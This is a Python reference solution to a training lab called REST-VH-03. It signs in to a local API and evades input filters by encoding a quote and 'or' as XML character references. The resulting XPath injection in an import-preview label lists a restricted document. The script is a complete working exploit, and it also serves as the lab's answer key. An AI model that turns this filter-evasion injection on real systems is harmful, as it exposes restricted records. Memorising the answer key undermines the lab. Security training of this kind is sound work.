#!/usr/bin/env python3
"""REST-VH-03 reference solution: records import preview, a vendor XML type past three filters.

1. Sign in to the Workplace API (POST /api/auth/token) as jordan.reyes.
2. Read /api/v2/openapi.json: the import preview also takes the scanning vendor's XML media type.
3. Map the layers: JSON labels follow a strict pattern; a vendor file is screened for quotes, &apos;/&quot;,
   markup declarations and the words or/and/not; labels are limited to 30 characters.
4. Write the quote and the "o" of "or" as XML character references (&#39; &#111;): the screen reads the raw
   text, the parser decodes them, and the parsed label is concatenated into the query.
5. Close starts-with() and add "or @id=(" ... so the trailing "')" the query appends closes a parenthesis:
   x')or@id=('DOC-2026-0242 (24 characters) lists the restricted document.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "REST-VH-03"
USERNAME = "jordan.reyes"
TARGET = "DOC-2026-0242"
PREVIEW = "/documents/import-preview"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None

    def call(self, method, path, body=None, content_type=None):
        headers = {"Accept": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def json(self, method, path, body=None, content_type=None):
        status, text = self.call(method, path, body, content_type)
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}


def error_code(payload):
    return (payload.get("error") or {}).get("code") if isinstance(payload, dict) else None


def vendor_file(label, department):
    return f"<records><record><label>{label}</label><department>{department}</department></record></records>"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)

    api = Client(args.url)
    status, text = api.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                            "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"signed in as {USERNAME}")

    # Way in: the OpenAPI entry lists a second media type for the request body.
    status, spec = api.json("GET", "/api/v2/openapi.json")
    content = (((spec.get("paths") or {}).get(PREVIEW) or {}).get("post") or {}).get("requestBody", {}).get("content", {})
    vendor = next((t for t in content if t != "application/json" and t.endswith("+xml")), None)
    if not vendor:
        finish(False, reason="the import preview has no XML media type in the OpenAPI document")
    log(f"import preview accepts {sorted(content)}; using {vendor}")
    status, listing = api.json("GET", "/api/v2/departments")
    codes = [d.get("code") for d in listing.get("departments") or [] if d.get("code")]
    department = "FIN" if "FIN" in codes else (codes[0] if codes else "FIN")
    endpoint = "/api/v2" + PREVIEW

    # Baseline: a normal vendor file works.
    status, reply = api.json("POST", endpoint, vendor_file("Reporting Toolkit Guide", department), vendor)
    log(f"baseline vendor file: HTTP {status}, batch {reply.get('batch')}")
    if status != 200:
        finish(False, reason=f"the vendor format is not accepted (HTTP {status} {error_code(reply)})")

    # Layer 1: JSON labels follow the pattern.  Layer 2: the raw vendor file is screened.
    status, reply = api.json("POST", endpoint, json.dumps({"records": [{"label": "x'", "department": department}]}),
                             "application/json")
    log(f"JSON label with a quote: HTTP {status} {error_code(reply)}")
    status, reply = api.json("POST", endpoint, vendor_file("x'", department), vendor)
    log(f"vendor label with a raw quote: HTTP {status} {error_code(reply)}")
    status, reply = api.json("POST", endpoint, vendor_file("x or y", department), vendor)
    log(f"vendor label with the word or: HTTP {status} {error_code(reply)}")

    # Quirk: character references are decoded after the screen. Does a decoded quote reach the query?
    status, reply = api.json("POST", endpoint, vendor_file("x&#39;", department), vendor)
    log(f"vendor label x&#39; (decodes to x'): HTTP {status} {error_code(reply)}")
    if error_code(reply) != "invalid_record":
        finish(False, reason=f"a decoded quote does not reach the query (HTTP {status} {error_code(reply)})")

    # Layer 3: 30 characters per decoded label. The query appends "')", so open a parenthesis for it.
    label = f"x&#39;)&#111;r@id=(&#39;{TARGET}"
    decoded = label.replace("&#39;", "'").replace("&#111;", "o")
    log(f"payload label {label!r} decodes to {decoded!r} ({len(decoded)} characters)")
    status, reply = api.json("POST", endpoint, vendor_file(label, department), vendor)
    matches = [m for r in reply.get("records") or [] for m in r.get("matches") or []]
    found = next((m for m in matches if m.get("id") == TARGET), None)
    if status != 200 or not found:
        finish(False, reason=f"the restricted record was not listed (HTTP {status} {error_code(reply)})")
    log(f"listed {found.get('id')}: {found.get('title')} ({found.get('classification')})")
    finish(True, document=found.get("id"), title=found.get("title"), classification=found.get("classification"),
           media_type=vendor, label=decoded)


if __name__ == "__main__":
    main()
